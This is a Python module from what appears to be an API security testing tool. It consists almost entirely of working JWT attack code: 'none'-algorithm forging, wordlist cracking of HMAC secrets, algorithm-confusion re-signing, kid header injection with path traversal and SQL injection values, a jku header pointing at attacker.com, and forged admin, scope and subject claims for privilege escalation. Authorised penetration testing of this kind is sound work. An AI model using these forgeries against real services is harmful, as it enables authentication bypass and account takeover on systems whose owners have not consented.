"""
JWT manipulation utilities for authentication bypass testing.
Handles decoding, tampering, forging, and analyzing JWT tokens.
"""

import json
import base64
import hmac
import hashlib
import time
from typing import Optional

from api_security_tester.utils.logger import log


def base64url_decode(data: str) -> bytes:
    """Decode base64url-encoded string with padding fix."""
    padding = 4 - len(data) % 4
    if padding != 4:
        data += "=" * padding
    return base64.urlsafe_b64decode(data)


def base64url_encode(data: bytes) -> str:
    """Encode bytes to base64url string (no padding)."""
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode("utf-8")


def decode_jwt(token: str) -> Optional[dict]:
    """
    Decode a JWT token without verification.
    Returns dict with 'header', 'payload', 'signature' keys.
    """
    try:
        parts = token.split(".")
        if len(parts) != 3:
            log.warning(f"Invalid JWT structure: expected 3 parts, got {len(parts)}")
            return None

        header = json.loads(base64url_decode(parts[0]))
        payload = json.loads(base64url_decode(parts[1]))
        signature = parts[2]

        return {
            "header": header,
            "payload": payload,
            "signature": signature,
            "raw_parts": parts,
        }

    except Exception as e:
        log.error(f"Failed to decode JWT: {e}")
        return None


def forge_jwt_none_algorithm(token: str) -> list:
    """
    Create tokens with 'none' algorithm variants (CVE-2015-9235).
    This tests if the server accepts unsigned tokens.
    """
    decoded = decode_jwt(token)
    if not decoded:
        return []

    none_variants = ["none", "None", "NONE", "nOnE"]
    forged_tokens = []

    for variant in none_variants:
        header = decoded["header"].copy()
        header["alg"] = variant

        header_b64 = base64url_encode(json.dumps(header).encode())
        payload_b64 = decoded["raw_parts"][1]

        # None algorithm = empty signature
        forged = f"{header_b64}.{payload_b64}."
        forged_tokens.append({
            "token": forged,
            "technique": f"alg={variant} (no signature)",
            "description": "Algorithm set to 'none' variant, signature removed",
        })

    return forged_tokens


def forge_jwt_tampered_payload(token: str, modifications: dict) -> Optional[dict]:
    """
    Create a token with modified payload fields but same signature.
    Tests if the server validates the signature properly.
    """
    decoded = decode_jwt(token)
    if not decoded:
        return None

    tampered_payload = decoded["payload"].copy()
    tampered_payload.update(modifications)

    payload_b64 = base64url_encode(json.dumps(tampered_payload).encode())

    # Keep original header and signature (signature won't match)
    forged = f"{decoded['raw_parts'][0]}.{payload_b64}.{decoded['signature']}"

    return {
        "token": forged,
        "technique": "payload_tamper",
        "description": f"Modified fields: {list(modifications.keys())}",
        "modifications": modifications,
    }


def forge_jwt_expired(token: str) -> Optional[dict]:
    """Create a token with a past expiration to test if server checks exp."""
    decoded = decode_jwt(token)
    if not decoded:
        return None

    tampered_payload = decoded["payload"].copy()
    tampered_payload["exp"] = int(time.time()) - 3600  # 1 hour ago

    payload_b64 = base64url_encode(json.dumps(tampered_payload).encode())
    forged = f"{decoded['raw_parts'][0]}.{payload_b64}.{decoded['signature']}"

    return {
        "token": forged,
        "technique": "expired_token",
        "description": "Token expiration set to 1 hour ago",
    }


def forge_jwt_future(token: str) -> Optional[dict]:
    """Create a token with far-future nbf/iat to test time validation."""
    decoded = decode_jwt(token)
    if not decoded:
        return None

    tampered_payload = decoded["payload"].copy()
    tampered_payload["iat"] = int(time.time()) + 86400 * 365  # 1 year future
    tampered_payload["exp"] = int(time.time()) + 86400 * 730  # 2 years future

    payload_b64 = base64url_encode(json.dumps(tampered_payload).encode())
    forged = f"{decoded['raw_parts'][0]}.{payload_b64}.{decoded['signature']}"

    return {
        "token": forged,
        "technique": "future_token",
        "description": "Token dates set to far future",
    }


def brute_force_jwt_secret(token: str, wordlist: list) -> Optional[dict]:
    """
    Attempt to crack the JWT signing secret using a wordlist.
    Only works for HMAC-based algorithms (HS256, HS384, HS512).
    """
    decoded = decode_jwt(token)
    if not decoded:
        return None

    algorithm = decoded["header"].get("alg", "HS256")

    hash_funcs = {
        "HS256": hashlib.sha256,
        "HS384": hashlib.sha384,
        "HS512": hashlib.sha512,
    }

    if algorithm not in hash_funcs:
        log.info(f"Algorithm {algorithm} is not HMAC-based, skipping brute force")
        return None

    signing_input = f"{decoded['raw_parts'][0]}.{decoded['raw_parts'][1]}"
    target_sig = base64url_decode(decoded["signature"])

    for secret in wordlist:
        computed = hmac.new(
            secret.encode("utf-8"),
            signing_input.encode("utf-8"),
            hash_funcs[algorithm]
        ).digest()

        if computed == target_sig:
            log.critical(f"JWT secret CRACKED: '{secret}'")
            return {
                "secret": secret,
                "algorithm": algorithm,
                "description": f"JWT signed with weak secret: '{secret}'",
            }

    return None


def forge_jwt_with_secret(token: str, secret: str, payload_mods: dict = None) -> Optional[str]:
    """
    Forge a valid JWT using a known secret, optionally modifying the payload.
    """
    decoded = decode_jwt(token)
    if not decoded:
        return None

    algorithm = decoded["header"].get("alg", "HS256")

    hash_funcs = {
        "HS256": hashlib.sha256,
        "HS384": hashlib.sha384,
        "HS512": hashlib.sha512,
    }

    if algorithm not in hash_funcs:
        return None

    payload = decoded["payload"].copy()
    if payload_mods:
        payload.update(payload_mods)

    # Extend expiration
    payload["exp"] = int(time.time()) + 86400

    header_b64 = decoded["raw_parts"][0]
    payload_b64 = base64url_encode(json.dumps(payload).encode())
    signing_input = f"{header_b64}.{payload_b64}"

    signature = hmac.new(
        secret.encode("utf-8"),
        signing_input.encode("utf-8"),
        hash_funcs[algorithm]
    ).digest()

    sig_b64 = base64url_encode(signature)
    return f"{header_b64}.{payload_b64}.{sig_b64}"


def analyze_jwt(token: str) -> dict:
    """
    Perform a comprehensive analysis of a JWT token.
    Returns security findings about the token structure.
    """
    decoded = decode_jwt(token)
    if not decoded:
        return {"error": "Failed to decode token"}

    findings = []
    header = decoded["header"]
    payload = decoded["payload"]

    # Check algorithm
    alg = header.get("alg", "MISSING")
    if alg == "none" or alg.lower() == "none":
        findings.append({
            "severity": "CRITICAL",
            "issue": "Algorithm set to 'none' - token is unsigned",
        })
    elif alg in ("HS256",):
        findings.append({
            "severity": "INFO",
            "issue": f"Using {alg} - ensure secret is strong (>256 bits)",
        })

    # Check for missing exp
    if "exp" not in payload:
        findings.append({
            "severity": "HIGH",
            "issue": "No expiration (exp) claim - token never expires",
        })
    else:
        exp = payload["exp"]
        if exp > time.time() + 86400 * 30:
            findings.append({
                "severity": "MEDIUM",
                "issue": f"Token expires far in the future (>30 days)",
            })

    # Check for sensitive data in payload
    sensitive_keys = ["password", "secret", "ssn", "credit_card", "private_key"]
    for key in payload:
        if any(s in key.lower() for s in sensitive_keys):
            findings.append({
                "severity": "HIGH",
                "issue": f"Potentially sensitive field in JWT payload: '{key}'",
            })

    # Check for admin/role fields (potential escalation targets)
    escalation_keys = ["role", "admin", "is_admin", "permissions", "groups", "scope"]
    for key in payload:
        if key.lower() in escalation_keys:
            findings.append({
                "severity": "INFO",
                "issue": f"Role/permission field found: '{key}' = '{payload[key]}' (privilege escalation target)",
            })

    return {
        "header": header,
        "payload": payload,
        "findings": findings,
    }


# ---------------------------------------------------------------------------
# Week 2: Advanced JWT Attack Primitives
# ---------------------------------------------------------------------------

def forge_jwt_algorithm_confusion(token: str) -> list:
    """
    Algorithm confusion attack (CVE-2016-10555).

    If the server uses RS256 (asymmetric), an attacker who obtains the public
    key can re-sign the token as HS256 using the public key as the HMAC
    secret. If the server's JWT library is misconfigured, it will verify the
    HS256 signature against the public key.

    Even without the real public key, we test if the server accepts HS256
    when it originally used RS/ES algorithms.
    """
    decoded = decode_jwt(token)
    if not decoded:
        return []

    original_alg = decoded["header"].get("alg", "")
    forged_tokens = []

    # Test switching from asymmetric to symmetric
    confusion_pairs = [
        ("RS256", "HS256"),
        ("RS384", "HS384"),
        ("RS512", "HS512"),
        ("ES256", "HS256"),
        ("PS256", "HS256"),
    ]

    for from_alg, to_alg in confusion_pairs:
        header = decoded["header"].copy()
        header["alg"] = to_alg

        header_b64 = base64url_encode(json.dumps(header).encode())
        payload_b64 = decoded["raw_parts"][1]

        # Sign with an empty key (tests if server accepts any HS256)
        signing_input = f"{header_b64}.{payload_b64}"
        for test_key in ["", "public", "secret"]:
            hash_func = {"HS256": hashlib.sha256, "HS384": hashlib.sha384,
                         "HS512": hashlib.sha512}.get(to_alg, hashlib.sha256)
            sig = hmac.new(
                test_key.encode(), signing_input.encode(), hash_func
            ).digest()
            sig_b64 = base64url_encode(sig)

            forged_tokens.append({
                "token": f"{header_b64}.{payload_b64}.{sig_b64}",
                "technique": f"alg_confusion_{from_alg}_to_{to_alg}",
                "description": (
                    f"Algorithm switched from {from_alg} to {to_alg}, "
                    f"signed with key='{test_key}'"
                ),
                "test_key": test_key,
            })

    return forged_tokens


def forge_jwt_kid_injection(token: str) -> list:
    """
    Key ID (kid) header injection attacks.

    The 'kid' header parameter tells the server which key to use for
    verification. Attackers can inject path traversal, SQL injection,
    or known filenames to trick the server into using a predictable key.
    """
    decoded = decode_jwt(token)
    if not decoded:
        return []

    forged_tokens = []
    kid_payloads = [
        ("", "empty_kid", "Empty kid forces default/null key"),
        ("../../dev/null", "path_traversal_null", "Read /dev/null as key (empty)"),
        ("../../etc/hostname", "path_traversal_hostname", "Use hostname as signing key"),
        ("' UNION SELECT 'secret' --", "sqli_kid", "SQL injection in kid to extract key"),
        ("key1", "known_kid", "Try common key identifier"),
        ("/dev/null", "absolute_null", "Absolute path to /dev/null"),
    ]

    for kid_value, technique, desc in kid_payloads:
        header = decoded["header"].copy()
        header["kid"] = kid_value

        # For null/empty key attacks, sign with empty string
        signing_key = ""
        if kid_value in ("key1",):
            signing_key = kid_value

        header_b64 = base64url_encode(json.dumps(header).encode())
        payload_b64 = decoded["raw_parts"][1]
        signing_input = f"{header_b64}.{payload_b64}"

        alg = decoded["header"].get("alg", "HS256")
        hash_func = {"HS256": hashlib.sha256, "HS384": hashlib.sha384,
                     "HS512": hashlib.sha512}.get(alg, hashlib.sha256)

        sig = hmac.new(
            signing_key.encode(), signing_input.encode(), hash_func
        ).digest()
        sig_b64 = base64url_encode(sig)

        forged_tokens.append({
            "token": f"{header_b64}.{payload_b64}.{sig_b64}",
            "technique": technique,
            "description": desc,
            "kid_value": kid_value,
        })

    return forged_tokens


def forge_jwt_jwk_injection(token: str) -> list:
    """
    JWK (JSON Web Key) header injection.

    Some JWT libraries allow the 'jwk' header to specify the verification
    key inline. An attacker can embed their own key and self-sign the token.
    """
    decoded = decode_jwt(token)
    if not decoded:
        return []

    forged_tokens = []
    # Create a simple symmetric key and embed it in the header
    test_secret = "attacker_controlled_key"
    header = decoded["header"].copy()
    header["jwk"] = {
        "kty": "oct",
        "k": base64url_encode(test_secret.encode()),
    }
    header["alg"] = "HS256"

    header_b64 = base64url_encode(json.dumps(header).encode())
    payload_b64 = decoded["raw_parts"][1]
    signing_input = f"{header_b64}.{payload_b64}"

    sig = hmac.new(
        test_secret.encode(), signing_input.encode(), hashlib.sha256
    ).digest()
    sig_b64 = base64url_encode(sig)

    forged_tokens.append({
        "token": f"{header_b64}.{payload_b64}.{sig_b64}",
        "technique": "jwk_header_injection",
        "description": "Embedded attacker-controlled JWK in header",
    })

    # Also try jku (JWK Set URL) header — just set it, don't host anything
    header2 = decoded["header"].copy()
    header2["jku"] = "https://attacker.com/.well-known/jwks.json"
    header2_b64 = base64url_encode(json.dumps(header2).encode())
    forged_tokens.append({
        "token": f"{header2_b64}.{payload_b64}.{decoded['signature']}",
        "technique": "jku_header_injection",
        "description": "Set jku to attacker-controlled URL",
    })

    return forged_tokens


def forge_jwt_claim_escalation(token: str) -> list:
    """
    Systematic privilege escalation via claim manipulation.

    Tries multiple escalation patterns beyond basic role changes:
    scope widening, audience manipulation, issuer spoofing, subject swap.
    """
    decoded = decode_jwt(token)
    if not decoded:
        return []

    payload = decoded["payload"]
    forged_tokens = []

    escalation_sets = [
        # Role escalation variants
        ({"role": "admin"}, "role_to_admin"),
        ({"role": "superadmin"}, "role_to_superadmin"),
        ({"admin": True, "is_admin": True}, "admin_flags"),
        ({"permissions": ["*"]}, "wildcard_permissions"),
        ({"scope": "admin read write delete"}, "scope_escalation"),
        ({"groups": ["administrators", "root"]}, "group_escalation"),
    ]

    # Subject swap: if there's a user_id or sub, try changing it
    if "sub" in payload:
        escalation_sets.append(
            ({"sub": "1"}, "subject_swap_to_user1")
        )
        escalation_sets.append(
            ({"sub": "admin"}, "subject_swap_to_admin")
        )
    if "user_id" in payload:
        escalation_sets.append(
            ({"user_id": 1}, "userid_swap_to_1")
        )

    # Audience manipulation
    if "aud" in payload:
        escalation_sets.append(
            ({"aud": "admin-api"}, "audience_to_admin_api")
        )

    # Issuer spoofing
    if "iss" in payload:
        escalation_sets.append(
            ({"iss": "trusted-service"}, "issuer_spoof")
        )

    for mods, technique in escalation_sets:
        tampered = payload.copy()
        tampered.update(mods)

        # Extend expiration
        tampered["exp"] = int(time.time()) + 3600

        payload_b64 = base64url_encode(json.dumps(tampered).encode())
        forged = f"{decoded['raw_parts'][0]}.{payload_b64}.{decoded['signature']}"

        forged_tokens.append({
            "token": forged,
            "technique": technique,
            "description": f"Claim escalation: {list(mods.keys())}",
            "modifications": mods,
        })

    return forged_tokens


def get_token_age(token: str) -> Optional[dict]:
    """Analyze token timing: issued-at, expiration, current age."""
    decoded = decode_jwt(token)
    if not decoded:
        return None

    payload = decoded["payload"]
    now = int(time.time())
    result = {}

    if "iat" in payload:
        result["issued_at"] = payload["iat"]
        result["age_seconds"] = now - payload["iat"]

    if "exp" in payload:
        result["expires_at"] = payload["exp"]
        result["ttl_seconds"] = payload["exp"] - now
        result["is_expired"] = now > payload["exp"]

    if "nbf" in payload:
        result["not_before"] = payload["nbf"]
        result["is_premature"] = now < payload["nbf"]

    if "iat" in payload and "exp" in payload:
        result["lifetime_seconds"] = payload["exp"] - payload["iat"]

    return result
